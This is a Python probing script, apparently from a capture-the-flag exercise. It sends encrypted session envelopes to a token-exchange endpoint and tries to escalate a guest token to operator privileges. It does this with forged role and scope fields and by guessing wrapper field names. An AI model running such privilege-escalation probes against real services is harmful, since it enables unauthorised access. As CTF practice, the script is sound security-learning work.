#!/usr/bin/env python3
"""Send correctly-encrypted gw/v1 envelopes (and variants) to /api/token/exchange."""
import sys, json, os, base64, time
sys.path.insert(0, '/home/thinh/ctf/bypassctf/scratch/73')
import gw

def main():
    g = gw.Gateway(); g.boot()
    print("sid", g.sid, "tok", g.token[:24], flush=True)
    time.sleep(1.0)
    tok = g.token
    pts = [
        b'{"op":"exchange","args":{}}',
        ('{"op":"exchange","args":{"guest_token":' + json.dumps(tok) + '}}').encode(),
        ('{"op":"exchange","args":{"token":' + json.dumps(tok) + ',"scope":"operator"}}').encode(),
        b'{"op":"status","args":{}}',
        ('{"guest_token":' + json.dumps(tok) + '}').encode(),
        ('{"guest_token":' + json.dumps(tok) + ',"role":"operator"}').encode(),
        b'{"typ":"operator","sub":"operator"}',
        b'{"op":"exchange","args":{"typ":"operator","sub":"operator"}}',
    ]
    n = 0
    for pt in pts:
        g.seq += 1
        seq = g.seq
        iv = os.urandom(12)
        out = g.key.encrypt(iv, pt, g.aad(seq))
        env = {"sid": g.sid, "seq": seq, "iv": gw.b64e(iv),
               "ct": gw.b64e(out[:-16]), "tag": gw.b64e(out[-16:])}
        st, hd, b = gw.http_post_json("/api/token/exchange", env)
        n += 1
        print("EXCH-ENV", n, pt[:60], "=>", st, b[:200], flush=True)
        time.sleep(0.9)

    # variants wrapping the envelope in common field names
    g.seq += 1
    seq = g.seq; iv = os.urandom(12)
    pt = b'{"op":"exchange","args":{}}'
    out = g.key.encrypt(iv, pt, g.aad(seq))
    env = {"sid": g.sid, "seq": seq, "iv": gw.b64e(iv), "ct": gw.b64e(out[:-16]), "tag": gw.b64e(out[-16:])}
    for f in ["envelope", "data", "payload", "body", "msg", "packet", "request", "encrypted", "e"]:
        obj = {f: env, "guest_token": tok}
        st, hd, b = gw.http_post_json("/api/token/exchange", obj)
        print("WRAP", f, "=>", st, b[:160], flush=True)
        time.sleep(0.9)
    print("DONE", flush=True)

if __name__ == '__main__':
    main()
